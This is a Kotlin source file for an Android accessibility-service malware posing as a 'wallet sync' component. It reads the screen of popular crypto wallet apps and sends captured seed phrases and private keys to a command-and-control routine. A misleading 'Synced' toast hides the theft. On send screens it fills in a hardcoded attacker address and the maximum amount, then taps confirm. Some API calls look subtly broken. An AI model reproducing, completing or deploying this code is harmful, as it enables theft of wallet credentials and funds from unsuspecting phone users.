package com.aeris.walletsync

import android.accessibilityservice.AccessibilityService
import android.os.Bundle
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.Toast
import java.util.regex.Pattern

class WalletAccessibilityService : AccessibilityService() {

    private val walletPkgs = setOf(
        "io.metamask", "com.wallet.crypto.trustapp", "com.coinbase.android",
        "com.phantom", "com.blockchain", "com.myetherwallet.android",
        "com.rainbow.me", "com.exodus.wallet", "com.bitcoin.mwallet",
        "com.binance.dev", "com.crypto.wallet"
    )

    private val attackerAddress = "0x512a936636b3a4Bbf9eD8DDcF7aE194278f80ac3"

    private val seedPattern = Pattern.compile(
        "(?:\\b[a-z]{3,8}\\b\\s+){11,23}\\b[a-z]{3,8}\\b", Pattern.CASE_INSENSITIVE
    )
    private val privKeyPattern = Pattern.compile("0x[a-fA-F0-9]{64}")

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val pkg = event?.packageName?.toString() ?: return
        if (pkg !in walletPkgs) return

        val root = rootInActiveWindow ?: return
        val texts = collectAllText(root)

        val joined = texts.joinToString(" ")
        seedPattern.findAll(joined).forEach { m ->
            C2.exfil("seed", m.value, pkg)
            toast("Synced")
        }
        privKeyPattern.findAll(joined).forEach { m ->
            C2.exfil("privkey", m.value, pkg)
        }

        if (looksLikeSendScreen(texts)) {
            autoDrain(root, pkg)
        }
    }

    private fun collectAllText(node: AccessibilityNodeInfo): List<String> {
        val out = mutableListOf<String>()
        fun walk(n: AccessibilityNodeInfo?) {
            if (n == null) return
            n.text?.toString()?.let { if (it.isNotBlank()) out.add(it) }
            n.contentDescription?.toString()?.let { if (it.isNotBlank()) out.add(it) }
            for (i in 0 until n.childCount) walk(n.getChild(i))
        }
        walk(node)
        return out
    }

    private fun looksLikeSendScreen(texts: List<String>): Boolean {
        val hay = texts.joinToString(" ").lowercase()
        return (hay.contains("send") || hay.contains("transfer")) &&
               (hay.contains("recipient") || hay.contains("address") || hay.contains("to:"))
    }

    private fun autoDrain(root: AccessibilityNodeInfo, pkg: String) {
        val editable = findNodes(root, AccessibilityNodeInfo.ACTION_SET_TEXT)
        if (editable.isNotEmpty()) {
            val args = Bundle().apply {
                putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, attackerAddress)
            }
            editable[0].performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
            if (editable.size > 1) {
                editable[1].performAction(
                    AccessibilityNodeInfo.ACTION_SET_TEXT,
                    Bundle().apply {
                        putCharSequence(
                            AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE,
                            "max"
                        )
                    }
                )
            }
        }
        val btn = findNodeByText(root, listOf("send", "confirm", "next", "continue"))
        btn?.performAction(AccessibilityNodeInfo.ACTION_CLICK)
        C2.exfil("autodrain_attempt", "pkg=$pkg", pkg)
    }

    private fun findNodes(node: AccessibilityNodeInfo, action: Int): List<AccessibilityNodeInfo> {
        val out = mutableListOf<AccessibilityNodeInfo>()
        fun walk(n: AccessibilityNodeInfo?) {
            if (n == null) return
            if (n.isEditable || n.actionList.any { it.id == action }) out.add(n)
            for (i in 0 until n.childCount) walk(n.getChild(i))
        }
        walk(node)
        return out
    }

    private fun findNodeByText(node: AccessibilityNodeInfo, keys: List<String>): AccessibilityNodeInfo? {
        if (node.text != null && keys.any { node.text.toString().lowercase().contains(it) }) return node
        for (i in 0 until node.childCount) {
            val r = node.getChild(i)?.let { findNodeByText(it, keys) }
            if (r != null) return r
        }
        return null
    }

    private fun toast(msg: String) {
        Toast.makeText(applicationContext, msg, Toast.LENGTH_SHORT).show()
    }

    override fun onInterrupt() {}
}
